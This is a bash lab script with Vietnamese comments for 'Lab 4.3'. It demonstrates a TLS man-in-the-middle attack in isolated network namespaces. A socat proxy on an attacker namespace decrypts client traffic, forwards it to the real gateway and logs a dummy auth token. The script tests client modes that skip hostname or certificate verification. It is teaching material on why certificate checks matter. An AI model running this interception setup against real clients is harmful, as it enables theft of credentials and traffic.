#!/bin/bash
# Lab 4.3: client TLS "có mã hoá" nhưng kiểm thiếu thì kẻ đứng giữa đọc được hết.
# Giả định: kẻ tấn công đã điều hướng được dev tới 10.0.1.66 (DNS giả, ARP giả, Wi-Fi giả...).
# atk chạy một proxy TLS: giải mã phía dev, mã hoá lại tới gw thật, ghi bản rõ ra log.
# Cần topology + setup.sh. Chạy: sudo bash mitm.sh
openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -keyout /tmp/self.key -out /tmp/self.crt \
  -days 30 -subj "/CN=gw.lab" -addext "subjectAltName=DNS:gw.lab" 2>/dev/null
cat pki/backend.crt pki/fleet.crt > /tmp/backend-chain.crt
ip netns exec gw ./tls_server > /tmp/gw.log &
GW=$!
run() {   # $1 = chứng chỉ atk dùng, $2 = key, $3 = chế độ client
  rm -f /tmp/atk.log
  ip netns exec atk socat -lu -v OPENSSL-LISTEN:8443,reuseaddr,cert=$1,key=$2,verify=0 \
    OPENSSL:10.0.1.1:8443,cafile=pki/root.crt,commonname=gw.lab 2>/tmp/atk.log &
  sleep 0.4
  r=$(ip netns exec dev ./tls_client -a 10.0.1.66 -n gw.lab -m $3 -s "AUTH token=7c1e4a90" 2>&1 | grep -E 'server trả|bắt tay thất bại' | head -1)
  sleep 0.3; kill $! 2>/dev/null; wait $! 2>/dev/null
  leak=$(grep -a -o 'token=[0-9a-f]*' /tmp/atk.log | head -1)
  printf '%-9s | %s\n          | atk đọc được: %s\n' "$3" "$r" "${leak:-(không gì)}"
}
for c in "backend chứng chỉ THẬT của backend.lab (cùng Fleet CA)|/tmp/backend-chain.crt|pki/backend.key" \
         "self chứng chỉ tự ký ghi CN=gw.lab|/tmp/self.crt|/tmp/self.key"; do
  IFS='|' read -r label crt key <<< "$c"
  echo "=== atk trình: ${label#* }"
  for m in ok nohost noverify; do run $crt $key $m; done
done
kill $GW
echo "=== gw thật đã nhận (qua proxy của atk):"; cat /tmp/gw.log
